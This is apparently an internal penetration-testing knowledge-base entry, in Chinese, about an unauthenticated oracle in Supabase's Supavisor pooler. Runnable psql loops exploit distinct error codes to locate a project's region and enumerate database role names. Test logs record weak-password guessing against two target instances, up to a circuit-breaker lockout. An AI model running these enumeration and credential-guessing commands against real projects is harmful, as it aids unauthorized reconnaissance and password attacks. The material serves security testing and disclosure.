# Supabase Supavisor 连接池：零凭据判定项目数据库托管区域 + 数据库角色名存在性

## 1. 前置条件 / 适用面

- 目标使用 **Supabase**（前端 bundle 里可见 `https://<ref>.supabase.co`、anon JWT 的 payload 含 `"ref"` 字段）。
- 已知**项目 ref**（20 位左右小写字母数字），**不需要** anon JWT、不需要数据库账号或口令。
- 只需能出网；**IPv4 足够**（pooler 主机名有 A 记录），不依赖 IPv6（只有原生 `db.<ref>.supabase.co` 对照组需要 IPv6）。
- 适用价值：把后续凭据验证的目标面从「未知区域 + 未知角色」收敛到「精确主机名 + 精确角色名」，避免在错误的区域主机上做无效凭据强度验证；同时可判定「该实例是否已因失败次数过多进入认证熔断」。

## 2. 原理

Supavisor（Supabase 的连接池组件）在 `pooler.supabase.com` 上**按租户 + 数据库角色**路由连接，连接串形如：

```
postgresql://<db_role>.<project_ref>@aws-<N>-<region>.pooler.supabase.com:6543/postgres
```

它在真正建立后端连接前要做多步判定，且每步的失败分支**不同**：

| 阶段 | 失败输出 | 含义 |
|---|---|---|
| ① 租户定位（host+ref） | `FATAL:  (ENOTFOUND) tenant/user <role>.<ref> not found` | 该区域没有这个租户 |
| ② 租户标识格式 | `FATAL:  (ENOIDENTIFIER) no tenant identifier provided (external_id or sni_hostname required)` | user 里没带 `.<ref>` 后缀 |
| ③ 角色查找（在已命中的租户内） | `FATAL:  (EAUTHQUERY) user not found in the database` | **租户存在，但该角色名不存在** |
| ④ 口令校验 | `FATAL:  password authentication failed for user "<role>"` | **角色存在**，只是口令错 |
| ⑤ 认证熔断 | `FATAL:  (ECIRCUITBREAKER) too many authentication failures, new connections are temporarily blocked` | 失败次数超阈值，新连接被临时屏蔽，**此时任何结论都不可信** |

⇒ ①②③④ 四类错误严格分化，且 ③④ 的分界**与提交的口令无关**（口令永远填错值也能拿到同样的分化），因此 ④ 与 ③ 构成**角色名存在性 oracle**；① 与 ④ 构成**区域判定 oracle**。⑤ 是使用该 oracle 的硬约束：**探测预算有限，超了就被屏蔽**。

## 3. 复现命令

### 3.1 判区域（遍历 aws-{0,1} × 各 region，只有 1 个命中）

```bash
REF='<project_ref>'
for r in aws-0-eu-north-1 aws-1-eu-north-1 aws-0-us-east-1 aws-1-us-east-1 \
         aws-0-us-west-2 aws-1-eu-west-1 aws-0-eu-central-1 aws-1-ap-northeast-1 \
         aws-0-ap-southeast-1 aws-1-ca-central-1; do
  printf '== %-24s ' "$r"
  PGPASSWORD=x psql -w \
    "host=$r.pooler.supabase.com port=6543 dbname=postgres user=postgres.$REF sslmode=require connect_timeout=8" \
    -c 'select 1' 2>&1 | grep -oE 'FATAL:.*' | head -1
  sleep 1
done
```

判据：
- `FATAL:  password authentication failed for user "postgres"` ⇒ **租户在该区域**（命中，且已进入口令校验）。
- `FATAL:  (ENOTFOUND) tenant/user postgres.<ref> not found` ⇒ 不在该区域。
- **无输出 / DNS 解析失败** ⇒ 该 region 主机名根本没有 A 记录（部分 region 未开池化入口），**不是**「租户不在该区域」，两者不可混为一谈。上机前先 `dig +short aws-N-<region>.pooler.supabase.com A` 过滤掉无 A 记录的候选。

> 同一区域有两个池化主机族 `aws-0-*` 与 `aws-1-*`，**都要试**：租户只挂在其中一个上（实测实例挂 `aws-1-eu-north-1`，`aws-0-eu-north-1` 不命中）。

### 3.2 判角色名存在性

```bash
REF='<project_ref>'
R='aws-1-eu-north-1.pooler.supabase.com'   # 用 3.1 命中的区域主机
for u in postgres supabase_admin authenticator pgbouncer \
         service_role admin anon authenticated dashboard_user pfcadmin; do
  printf '%-16s ' "$u"
  PGPASSWORD='x' psql -w \
    "host=$R port=6543 dbname=postgres user=$u.$REF sslmode=require connect_timeout=8" \
    -c 'select 1' 2>&1 | grep -oE 'FATAL:.*' | head -1
  sleep 1
done
```

期望输出（两实例合并基线）：

```
postgres         FATAL:  password authentication failed for user "postgres"          ← 存在
supabase_admin   FATAL:  password authentication failed for user "supabase_admin"    ← 存在
authenticator    FATAL:  password authentication failed for user "authenticator"     ← 存在
pgbouncer        FATAL:  password authentication failed for user "pgbouncer"         ← 存在（池化层角色，常见但非必然）
service_role     FATAL:  (EAUTHQUERY) user not found in the database                 ← 不存在
admin            FATAL:  (EAUTHQUERY) user not found in the database                 ← 不存在
anon             FATAL:  (EAUTHQUERY) user not found in the database                 ← 不存在
authenticated    FATAL:  (EAUTHQUERY) user not found in the database                 ← 不存在
dashboard_user   FATAL:  (EAUTHQUERY) user not found in the database                 ← 不存在
pfcadmin         FATAL:  (EAUTHQUERY) user not found in the database                 ← 不存在
```

无租户后缀（对照）：
```bash
PGPASSWORD=x psql -w "host=$R port=6543 dbname=postgres user=postgres sslmode=require connect_timeout=8" -c 'select 1'
# → FATAL:  (ENOIDENTIFIER) no tenant identifier provided (external_id or sni_hostname required)
```

**关键**：`pass=x` 换成任何值，两组输出完全不变 ⇒ 分化不依赖口令，是存在性判定而非认证失败。

> 注意 `service_role` / `anon` 在**数据库角色层不存在**，它们是 PostgREST 的 JWT role，不是 Postgres 角色名；把它们当 DB 用户来试是常见误判点。

### 3.3 反例保护（必做，证明 oracle 属 pooler 层）

直连原生 Postgres 主机 `db.<ref>.supabase.co:5432`（**该主机通常只有 AAAA 记录，需要 IPv6 出口**），对**存在与不存在**的用户名各探一次：

```bash
for u in postgres supabase_admin pfcadmin; do
  printf '%-16s ' "$u"
  PGPASSWORD=x psql -w "host=db.$REF.supabase.co port=5432 dbname=postgres user=$u sslmode=require connect_timeout=8" \
    -c 'select 1' 2>&1 | grep -oE 'FATAL:.*' | head -1
  sleep 1
done
```

若三个用户名**全部**回 `FATAL: password authentication failed`（`pfcadmin` 在 pooler 上是 EAUTHQUERY，此处也变成 28P01）⇒ 原生直连主机不做存在性区分，3.2 的分化是 **Supavisor 池化层独有特性**，不是本机客户端、DNS 或网络造成的假象。

> 无 IPv6 时的替代：手写原生启动包（StartupMessage + 读第一条 'R' 消息，不完成认证）。四个用户名应返回**逐字节相同**的 `R_AuthRequest(SCRAM-SHA-256)`（`raw = b'R\x00\x00\x00\x17\x00\x00\x00\nSCRAM-SHA-256\x00\x00'`）。

## 4. 判据汇总

成立条件（缺一不可）：
1. 区域：候选 host 中**恰好一个**回 `28P01`，其余全部 `ENOTFOUND`（或无 A 记录，需先排除）；
2. 角色：候选角色名稳定分成 `28P01`（存在）与 `EAUTHQUERY`（不存在）两簇；
3. 口令无关性：把 `PGPASSWORD` 换成任意值，两簇结果不变；
4. 反例保护：原生直连主机对同一批用户名**无分化**；
5. 全程未出现 `ECIRCUITBREAKER`（出现即说明本轮失败次数已污染样本）。

## 5. 影响边界（不超卖）

- **未取得任何数据库会话**。
  - 实例 A：65 次常见弱凭据组合（`postgres/postgres`、`postgres/<ref>`、`<ref>/<ref>`、`supabase/supabase`、`admin/admin`、`root/root`、`test/test`、品牌与年份变体）全部 `28P01`。
  - 实例 B：**仅前 7 组**真正进入口令校验且全 `28P01`（`postgres/postgres`、`postgres/<ref>`、`postgres/<品牌>`、`postgres/<品牌>123`、`postgres/<品牌>@<年份>`、`postgres/supabase`、`postgres/password`）；第 8 组起回 `(ECIRCUITBREAKER) too many authentication failures`，**后 23 组根本没有被校验**，不构成有效阴性样本。
- 泄露内容仅两项：① 项目数据库托管区域；② 数据库内角色名集合（本族项目通常就是 Supabase 标准的 `postgres` / `supabase_admin` / `authenticator`，外加池化层的 `pgbouncer`）。
- 不含任何业务表、列、行数据；无写操作、无副作用。
- 定级 low：该分化是 Supabase 平台级特性（非目标自身配置错误），但它对**具体项目**实际回吐了区域与角色名，属目标侧信息泄露。

## 6. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 所有区域都回 `ENOTFOUND` | ref 拼错；或项目已暂停/删除（暂停项目的租户在 pooler 上会下线） |
| 部分区域无输出 / 解析失败 | 该 region 主机名**没有 A 记录**，不是「租户不在」；`dig` 先过滤 |
| 所有区域都超时 | 出网被拦；确认 `dig aws-1-<region>.pooler.supabase.com A` |
| 回 `ENOIDENTIFIER` | user 里漏了 `.<ref>` 后缀，这不是「角色不存在」 |
| 回 `28P01` 但换了区域也一样 | 只在**命中的那个区域**才有意义；未命中区域只会 ENOTFOUND，出现多处 28P01 需交叉验证是否有同名租户 |
| 回 `(ECIRCUITBREAKER) too many authentication failures` | 失败次数超阈值，新连接被临时屏蔽。**必须停手**，换时间窗再来；此时的所有否定结论都不成立 |
| 直接连 `db.<ref>.supabase.co:5432` 解析失败 | 该主机只有 AAAA，需要 IPv6 出口；或用 `--resolve` 手工钉 IPv6 |
| 直接连 `db.<ref>.supabase.co:5432` 只得到同一种错 | 正常，原生主机防枚举；判据必须走 pooler |
| 走本机/平台 HTTP 代理 | psql 是 TCP 直连，一般不受影响；python 封装客户端注意 `trust_env` 与 SSL 校验设置 |

## 7. 与既有条目的边界

- 本条是**纯 TCP/TLS 的 Postgres 协议层**信息面，与 PostgREST / GoTrue 的 HTTP 面完全不同（后者见 kb#829、kb#27287、kb#27291 等）。两者可叠加：HTTP 面拿 anon JWT 与项目 ref，本条拿数据库区域与角色名。
- 本条只记录「被判定的信息」，**不记录任何口令尝试成功**；弱凭据验证失败这一点本身是有价值的 negative 基线，尤其是它同时给出了「熔断阈值大约在 7~8 发失败之后」这一操作事实。

## 8. 实测记录

### 实例 A — 2026-11-10 23:02–23:16 UTC
- 环境：Linux 容器，`psql 16`（PostgreSQL 官方客户端）+ `dig`；全程无凭据、无写操作、无字典
- 区域命中：`aws-1-ap-northeast-1.pooler.supabase.com:6543`
- 区域排除：`aws-0-us-east-1` / `aws-1-us-west-1` / `aws-0-eu-central-1` / `aws-0-ap-southeast-1` / `aws-1-us-east-2` / `aws-1-eu-west-1` / `aws-0-sa-east-1` 等全部 `ENOTFOUND`
- 角色三存在：`postgres` / `supabase_admin` / `authenticator`
- 角色三不存在：`pfcadmin` / `admin` / `service_role`
- 反例对照：`db.<ref>.supabase.co:5432`（IPv6）对 4 个用户名的原生启动包探测全部只回 `R_AuthRequest(SCRAM-SHA-256)`
- 证伪条件：若某个「不存在」角色名在任意口令下返回 `28P01`（而不是 `EAUTHQUERY`），则角色 oracle 不成立

### 实例 B — 2026-11-12 17:35–17:38 UTC（task#231）
- 环境：ARTEX 执行机 Linux，`psql 18.6`；共 77 次连接、≤2 conn/s、零凭据、零写操作
- 区域判定：覆盖 **34 个组合**（aws-{0,1} × us-east-1 / us-east-2 / us-west-1 / us-west-2 / eu-central-1 / eu-central-2 / eu-west-1 / eu-west-2 / eu-west-3 / **eu-north-1** / ap-south-1 / ap-southeast-1 / ap-southeast-2 / ap-northeast-1 / ap-northeast-2 / sa-east-1 / ca-central-1）
  - **唯一命中**：`aws-1-eu-north-1.pooler.supabase.com:6543`（13.60.102.132 / 51.21.189.77）→ `password authentication failed for user "postgres"`
  - 其余 33 个 → `(ENOTFOUND) tenant/user postgres.<ref> not found`
  - 另 ap-northeast-3 / me-central-1 / me-south-1 / ap-south-2 / il-central-1 / af-south-1 无 A 记录
- 角色存在性（10 次）：存在 = `postgres` / `supabase_admin` / `authenticator` / `pgbouncer`；不存在 = `service_role` / `admin` / `anon` / `authenticated` / `dashboard_user` / `pfcadmin`
- 反例对照：`db.<ref>.supabase.co`（仅 AAAA `2a05:d016:571:a414:5c94:d1fe:57f5:f4a2`）IPv6 直连 5432，`postgres` / `supabase_admin` / `pfcadmin` 三用户名**一律** `password authentication failed`，无分化
- 弱凭据阴性基线：前 7 组全 `28P01`；第 8 组起 `(ECIRCUITBREAKER) too many authentication failures, new connections are temporarily blocked`，后 23 组未进入校验
- 未取得数据库会话，未读一行业务数据
- 证伪条件：① 换任意口令后存在/不存在两簇发生变化 ⇒ 角色 oracle 不成立；② 某候选口令返回 `select` 结果 ⇒ 阴性结论被推翻；③ `db.<ref>` 原生主机对 `pfcadmin` 也回 EAUTHQUERY ⇒ 对照失效